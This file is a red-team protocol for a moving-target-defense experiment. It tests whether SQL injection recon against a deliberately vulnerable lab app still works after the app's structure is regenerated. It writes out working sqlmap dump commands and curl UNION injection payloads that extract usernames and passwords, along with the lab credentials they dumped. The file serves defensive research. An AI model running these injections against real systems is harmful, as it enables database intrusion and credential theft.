# Red-team protocol (M2) - "does attacker knowledge expire?"

Repeatable 4-phase protocol used to measure whether STRUCTURE regeneration makes
recon knowledge go stale. This file is the reproducible procedure behind the
`## Attacks` and `## Attacker map-time vs defender change-time` tables in
`../results/RESULTS.md`. Someone else should be able to re-run it end to end.

## Scope and honesty note (read first)
- Wedge A (injection) only. SQLi via sqlmap + curl. No XSS / BOLA / other classes.
- The 3 public routes (`page=home|lookup|guestbook`) and their params (`id`, `body`)
  are **known a priori** from the app design; this protocol does NOT independently
  enumerate/discover routes (no fuzzing of the dispatch param, no wordlist). Phase 1
  "recon" is really *injection-point identification + table dump on the already-known
  param `id`*. Do not read the request counts as a route-discovery cost.
- Targets are our own deliberately vulnerable lab only (see `../docker-compose.yml`).
  Everything runs from the `attacker` container on the `lab` network.

## Targets (from inside the attacker container)
| Role | URL from attacker container | Host-published port |
|---|---|---|
| ORIGINAL (via gateway) | `http://gateway:8080/index.php` | `127.0.0.1:8080` |
| v1 variant (via gateway_v1) | `http://gateway_v1:8080/index.php` | `127.0.0.1:8081` |

Both gateways listen on container port 8080; the host maps them to 8080 / 8081.
Inside the lab network always use the service name + 8080.

## Prereqs
```
cd projects/poc-structure-mtd
docker compose build attacker          # sqlmap 1.10.11 + curl; proof in attack/logs/attacker_build_check.txt
docker compose up -d                    # brings up target, gateway, target_v1, gateway_v1, attacker
docker compose exec attacker sqlmap --version
docker compose exec attacker curl --version
```
Run every phase command below with `docker compose exec attacker <cmd>` (or from an
interactive `docker compose exec attacker sh`). Save stdout to the listed log path.

## How timing and request counts are captured
- **Wall-clock:** wrap each phase in `S=$(date +%s); <cmd>; echo $(( $(date +%s) - S ))`.
  Phases 3 and 4 emit the delta as a `=====PHASEn_WALLCLOCK_SECONDS=...=====` marker
  appended to the log.
- **Phase 1 request count (35):** sqlmap's own HTTP traffic logger is on
  (`[INFO] setting file for logging HTTP traffic` at the top of the log); the count is
  taken from sqlmap's "total of N HTTP(s) requests" line plus the dump requests, and is
  auditable against the GET lines in `phase1_recon_original.log`.
- **Phase 4 request count (602):** this is a **self-reported script marker**
  (`=====PHASE4_HTTP_REQUEST_COUNT=602=====`), NOT an audited traffic dump - sqlmap was
  not run at traffic-logging verbosity here. For future auditable counts, run sqlmap
  with `-v3`/traffic logging enabled and count from the traffic file.

---

## Phase 1 - RECON + BASELINE on the ORIGINAL (:8080)
Identify the injection point on the known param `id` and dump the users table in one pass.
```
sqlmap -u "http://gateway:8080/index.php?page=lookup&id=1" -p id \
       --technique=U --batch --dump -T users
```
Then persist attacker memory by hand (route/param map + injection facts + exfiltrated
rows + cost) to:
```
attack/memory/recon-original.json
```
Log -> `attack/logs/phase1_recon_original.log`.
Expected: `id` is UNION-injectable (SQLite, 2 cols); users table dumped
(admin/admin, gordonb/abc123, smithy/password). Logged cost: 35 req / ~2 s.

## Phase 2 - BASELINE exploit confirmation
Covered by the `--dump` in Phase 1 (rows exfiltrated = exploit success). The exact
original UNION payload saved to memory is:
```
page=lookup&id=1' UNION ALL SELECT NULL,CHAR(...)-- -
```

## Phase 3 - REPLAY saved memory UNCHANGED against v1 (:8081), NO new recon
Fire the original's payloads/names at v1 via curl, then a sqlmap replay restricted to
the saved technique with no re-crawl.
```
# R1 benign public route still resolves (gateway keeps public names stable)
curl -s "http://gateway_v1:8080/index.php?page=lookup&id=1"
# R2 exact original UNION payload (urlencoded)
curl -s "http://gateway_v1:8080/index.php?page=lookup&id=1%27%20UNION%20ALL%20SELECT%20NULL%2CNULL--%20-"
# R3 simple quote-break UNION dump attempt
curl -s "http://gateway_v1:8080/index.php?page=lookup&id=1%27%20UNION%20SELECT%20username%2Cpassword%20FROM%20users--%20-"
# R4 sanity: a renamed INTERNAL name the attacker would NOT know -> should 404
curl -s "http://gateway_v1:8080/index.php?q_606ce223=r_cac6041e&q_2721692c=1"
# R5 sqlmap replay of saved technique only, no crawl
sqlmap -u "http://gateway_v1:8080/index.php?page=lookup&id=1" -p id \
       --technique=U --batch
```
Log -> `attack/logs/phase3_replay_v1.log`.
Expected: public route resolves (`Adam Admin`), but every injection returns empty
`<pre></pre>` (sink parameterized in regeneration); sqlmap: "all tested parameters do
not appear to be injectable". The renamed internal names (R4) 404.

## Phase 4 - ADAPTIVE round on v1 (:8081), fresh recon allowed, FIXED budget
**Budget cap set and recorded for this run: <=180 s wall-clock and <=2000 requests.**
(The actual run consumed 147 s / 602 req - both under cap; use the 147s/602req figures
as the budget context in RESULTS.md.)
```
sqlmap -u "http://gateway_v1:8080/index.php" --crawl=1 --forms \
       --technique=U --batch --dump
```
Log -> `attack/logs/phase4_adaptive_v1.log`.
Expected: crawler "found a total of 6 targets" instantly (same second), re-maps the
public structure, but all params (`id`, `page`, POST `body`) report not injectable;
0 rows exfiltrated within budget.

> Note on the "~7 req to re-map v1" figure in RESULTS.md: it is an **estimate** from
> `--crawl` over a 3-route index, not a logged per-request count. The only logged facts
> are "found a total of 6 targets" and a single same-second timestamp (instantaneous).

## Phase 5 - tripwire observation (observe only, do not build - M3)
Note any request that hit a stale/renamed internal route (e.g. Phase 3 R4's 404). On
this gateway a bad `page` value 404s identically to the original, so there is no
distinguishing stale-route signal at the public layer (0 tripwire hits). Recorded as
data only.

## Outputs produced
- `attack/memory/recon-original.json` - persistent attacker memory.
- `attack/logs/phase1_recon_original.log`
- `attack/logs/phase3_replay_v1.log`
- `attack/logs/phase4_adaptive_v1.log`
- `attack/logs/attacker_build_check.txt`
- Rows in `../results/RESULTS.md` (`## Attacks`, `## Attacker map-time vs defender change-time`).
